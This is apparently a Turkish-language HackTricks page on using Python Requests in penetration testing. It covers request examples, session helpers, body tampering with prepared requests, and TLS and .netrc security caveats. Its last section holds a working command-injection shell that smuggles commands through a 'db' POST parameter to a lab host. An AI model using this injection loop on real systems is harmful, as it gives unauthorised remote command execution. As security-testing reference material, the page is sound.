# <span class="translation-source-anchor" id="web-requests"></span>Web İstekleri

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="python-requests"></span>Python İstekleri

Bu örneklerde Requests'in belgelenmiş istek bağımsız değişkenleri, yanıt özellikleri, çok parçalı dosya demetleri ve oturumları kullanılır.<sup>[[1]](#references)</sup> `verify=False` örnekleri TLS sertifika doğrulamasını devre dışı bırakır ve yalnızca kontrollü testlerle sınırlı tutulmalıdır.<sup>[[1]](#references)</sup>

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {"<FILE_PARAMETER_NAME>" : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")




##### Example Functions
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match('<a href="\/info\/([^"]*)">' + name + '</a>', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## <span class="translation-source-anchor" id="prepared-requests-for-payload-control"></span>Yük denetimi için hazırlanmış istekler

Bir `PreparedRequest`, gönderilmeden önce son URL'yi, başlıkları ve kodlanmış gövdeyi gösterir. Oturum çerezlerinin veya kimlik doğrulamanın uygulanması gerektiğinde `Session.prepare_request()` ( `Request.prepare()` yerine) ile oluşturun; hazırlanmış akışın ortam proxy/CA ayarlarına da uyması gerektiğinde, bunları `merge_environment_settings()` ile açıkça birleştirin.<sup>[[1]](#references)</sup>

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

Bu, bir istismarın standart dışı kodlama gerektirdiği veya oluşturulan yükü `response.request` içinde saklanan istekle karşılaştırırken kullanışlıdır. Bu, ham HTTP işlemleri için bir araç değildir: Requests başlıkları büyük/küçük harfe duyarsız bir eşlemede saklar; bu nedenle yinelenen bir ad atanırsa önceki değer değiştirilir. [HTTP istek kaçakçılığı testlerinin](../../pentesting-web/http-request-smuggling/README.md) gerektirdiği hatalı istek satırlarını veya birbirinden farklı yinelenen `Content-Length`/`Transfer-Encoding` alanlarını göndermek için düşük seviyeli bir gönderici kullanın.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="session-isolation-implicit-credentials-and-tls-state"></span>Oturum yalıtımı, örtük kimlik bilgileri ve TLS durumu

Oturum, varsayılan olarak ortam yapılandırmasına güvenir. Açıkça kimlik doğrulama bilgisi sağlanmazsa Requests, `.netrc` dosyasından Basic kimlik bilgileri alabilir; ayrıca ortam değişkenlerinden proxy yapılandırmasını ve CA paketi yollarını içe aktarabilir. Saldırgan denetimindeki URL'leri getiren betiklerde bu örtük girdileri devre dışı bırakın ve yalnızca amaçlanan laboratuvar proxy'sini/CA'sını açıkça yapılandırın. 2.32.4 öncesindeki sürümler, kötü amaçla hazırlanmış bir URL verildiğinde yanlış ana makine için `.netrc` kimlik bilgilerini seçebiliyordu; yükseltmenin mümkün olmadığı durumlarda belgelenmiş geçici çözüm `Session.trust_env = False` kullanmaktır.<sup>[[1]](#references)[[4]](#references)</sup>

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"  # Prefer a lab CA over verify=False
s.proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
```

`verify=False` kullanan bir oturumu, doğrulanmış TLS gerektiren oturumlardan ayrı tutun. Requests'in 2.32.0 öncesi sürümlerinde, ilk olarak `verify=False` ile açılan bir bağlantı, bu isteklerde `verify=True` belirtilmiş olsa bile aynı kaynak için daha sonraki isteklerde yeniden kullanılabiliyordu; yükseltme bu havuz durumu sorununu giderir, ancak yalıtım, istismar betiklerinin denetlenmesini de kolaylaştırır.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="reliable-exploit-loops"></span>Güvenilir istismar döngüleri

Requests varsayılan bir zaman aşımı uygulamaz. `(connect, read)` zaman aşımı, toplam duvar saati süresi için bir son tarih değildir: okuma bileşeni, istemcinin alınan baytlar arasında ne kadar bekleyeceğini sınırlar. Hedef `Location` değerini denetliyorsa otomatik yönlendirmeleri devre dışı bırakın ve yeni bir istek göndermeden önce her adımı doğrulayın; yönlendirmeler etkinse `response.history` değerini inceleyin. Büyük veya güvenilmeyen yanıtlar için `stream=True` kullanın, sınırlı boyutta parçalar halinde yineleyin ve havuzdaki bağlantının serbest bırakılması için yanıtı bir bağlam yöneticisiyle kapatın.<sup>[[1]](#references)</sup>

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## <span class="translation-source-anchor" id="python-cmd-to-exploit-an-rce"></span>RCE istismarı için Python komutu

Komut döngüsü, Python'ın `Cmd` sınıfını alt sınıflandırır; `default` yöntemi tanınmayan komut öneklerini işler, `cmdloop` girdi satırlarını yönlendirir ve `re.DOTALL` çıkarma deseninin satır sonlarını aşmasını sağlar.<sup>[[2]](#references)[[3]](#references)</sup>

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1


term = Terminal()
term.cmdloop()
```



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Requests Geliştirici Arayüzü](https://requests.readthedocs.io/en/stable/api/)
- [2] [Python `cmd` — Satır tabanlı komut yorumlayıcıları desteği](https://docs.python.org/3/library/cmd.html)
- [3] [Python `re` — Düzenli ifade işlemleri](https://docs.python.org/3/library/re.html)
- [4] [Requests, kötü amaçlı URL'ler aracılığıyla `.netrc` kimlik bilgilerinin sızmasına karşı savunmasız](https://github.com/psf/requests/security/advisories/GHSA-9hjg-9r4m-mvj7)
- [5] [Requests `Session` nesnesi, `verify=False` ile ilk isteği yaptıktan sonra istekleri doğrulamaz](https://github.com/psf/requests/security/advisories/GHSA-9wx4-h78v-vm56)
{{#include ../../banners/hacktricks-training.md}}
